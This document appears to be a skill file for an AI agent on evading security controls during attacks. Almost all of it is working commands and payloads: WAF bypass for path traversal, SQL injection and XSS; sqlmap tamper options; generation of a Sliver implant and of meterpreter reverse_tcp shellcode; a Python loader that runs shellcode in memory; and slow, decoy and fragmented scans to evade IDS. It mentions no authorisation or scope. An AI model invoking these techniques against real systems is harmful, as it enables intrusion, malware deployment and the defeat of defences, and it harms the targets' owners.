---
name: evasion
description: "Invoke this skill when scans are being blocked by WAF/IDS/rate limiting, or when payloads are detected by AV. Covers: WAF bypass techniques, payload obfuscation, traffic fragmentation, timing evasion, and AV evasion via Sliver garble."
---

# evasion: bypass WAF, IDS, AV detection

## Detect what is blocking you first

```bash
TARGET="https://example.com"

# Check WAF presence
wafw00f $TARGET 2>/dev/null | grep -E "(WAF|firewall|detected)"

# Check via nmap
nmap -p 80,443 --script http-waf-detect,http-waf-fingerprint TARGET 2>/dev/null

# Manual: check response headers for WAF signatures
curl -sI "$TARGET" | grep -iE "(cf-ray|x-sucuri|x-cdn|x-fw|x-waf|server: cloudflare)"
```

## WAF bypass techniques

### HTTP-level bypass

```bash
# Case variation (bypass lowercase matching)
curl -X "GeT" "$TARGET/admin"

# URL encoding
curl "$TARGET/%61%64%6d%69%6e"           # /admin encoded
curl "$TARGET/..%2F..%2Fetc%2Fpasswd"   # path traversal encoded

# Double encoding
curl "$TARGET/%2561dmin"                  # %25 = %

# Unicode normalization bypass
curl "$TARGET/ǎdmin"                     # Unicode lookalike

# Parameter pollution
curl "$TARGET/api?action=read&action=delete"

# Content-Type confusion
curl -X POST "$TARGET/api" \
  -H "Content-Type: application/json;charset=utf-7" \
  -d '{"x":"+ADw-script+AD4-alert(1)+ADw-/script+AD4-"}'

# Chunked transfer encoding (bypass body inspection)
curl -X POST "$TARGET/api" \
  -H "Transfer-Encoding: chunked" \
  --data-binary $'3\r\nabc\r\n0\r\n\r\n'
```

### SQL injection WAF bypass

```bash
# Comment variations
' OR 1=1--
' OR 1=1#
' OR/*comment*/1=1--

# Case mixing
' oR 1=1--
' Or 1=1--

# Whitespace alternatives
'/**/OR/**/1=1--
'%09OR%091=1--    # tab

# Function encoding
' OR CHAR(49)=CHAR(49)--
' OR HEX(1)=HEX(1)--

# Scientific notation
1e0 UNION 1e0 SELECT...

# sqlmap tamper scripts (most effective)
sqlmap -u "$TARGET?id=1" \
  --tamper=space2comment,charencode,randomcase,between \
  --batch --dbs --level 3 --risk 2
```

### XSS WAF bypass

```bash
# dalfox with WAF bypass mode
dalfox url "$TARGET" --waf-evasion --skip-mining-dom

# Manual bypass payloads
# Script tag variations:
# <ScRiPt>alert(1)</ScRiPt>
# <script/x>alert(1)</script>
# <SCRIPT SRC=data:,alert(1)></SCRIPT>
# <svg onload=alert(1)>
# <img src=x onerror=alert(1)>
# <details open ontoggle=alert(1)>
# <iframe srcdoc="<script>alert(1)</script>">

# Event handler variations:
# onmouseover, onmouseenter, onfocus, onclick
# onpointerover, onpointerenter (less filtered)

# HTML entity encoding
# &#x61;&#x6C;&#x65;&#x72;&#x74;(1)   = alert(1)

# Unicode escape in JS context
# alert(1)   = alert(1)
```

## Payload obfuscation (AV evasion)

### Sliver garble obfuscation (best — Go AST level)

```bash
# Compile with garble (symbols randomized, strings encrypted, control flow mangled)
# Requires git in PATH — already in Dockerfile.sliver

echo "generate --mtls sliver-server \
  --os linux --arch amd64 \
  --save /tmp/implant-$(date +%s) \
  --name implant-$(date +%s) \
  --format executable
exit" | sliver-client --config /sliver-data/operator.cfg

# Garble is applied automatically by Sliver when available
# Binary will differ on each compilation (polymorphic)
```

### msfvenom with encoders

```bash
# Encode payload multiple times
msfvenom-gen linux elf LHOST LPORT /tmp/encoded.elf x86/shikata_ga_nai 10

# Custom encoder combo
msfvenom-gen windows exe LHOST LPORT /tmp/encoded.exe x86/shikata_ga_nai 5

# Generate raw shellcode and wrap in custom loader
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=LHOST LPORT=LPORT \
  -f raw -o /tmp/shellcode.bin

# Custom Python loader (wraps shellcode in memory execution)
cat > /tmp/loader.py << 'PYLOAD'
import ctypes, os
sc = open("/tmp/shellcode.bin","rb").read()
buf = ctypes.create_string_buffer(sc)
fn = ctypes.cast(buf, ctypes.CFUNCTYPE(ctypes.c_void_p))
ctypes.windll.kernel32.VirtualProtect(ctypes.cast(fn, ctypes.c_void_p),
  len(sc), 0x40, ctypes.byref(ctypes.c_ulong()))
fn()
PYLOAD
```

## Traffic evasion (IDS bypass)

### Timing evasion (slow scan)

```bash
# Ultra-slow nmap (evade threshold-based IDS)
nmap -T1 --scan-delay 5s --max-rate 1 -sV -p 22,80,443 TARGET

# Randomize scan order
nmap -T2 --randomize-hosts -p 22,80,443 10.0.0.0/24

# Nuclei with low rate
nuclei -u TARGET -rl 2 -bs 1 -c 1 -timeout 10

# gobuster slow (3 req/sec)
gobuster dir -u http://TARGET -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt \
  -t 1 --delay 350ms
```

### Decoy scans (IDS confusion)

```bash
# Nmap decoys (mix real scan with fake sources)
nmap -D 192.168.1.1,192.168.1.2,ME TARGET -sV -p 22,80

# Fragmented packets (bypass packet inspection)
nmap -f -sV TARGET
nmap --mtu 8 -sV TARGET
```

### Domain fronting / CDN routing

```bash
# Route traffic through CDN if target has CDN partner
# (requires CDN account with shared infrastructure)
# Not covered here — manual technique
```

## Check if evading successfully

```bash
# Verify WAF bypass worked
curl -s -o /dev/null -w "%{http_code}" "$TARGET/admin"
# 200 = bypass worked, 403/406/429 = still blocked

# Check if payload getting through
curl -s "$TARGET/api?x=%27+OR+1%3D1--" -w "\n%{http_code}\n"
# 500 = SQL error (vuln + bypass), 403 = WAF blocked

# Rate limit detection
for i in {1..10}; do
  code=$(curl -s -o /dev/null -w "%{http_code}" "$TARGET")
  echo "$i: $code"
  sleep 0.5
done
# 429 = rate limited
```
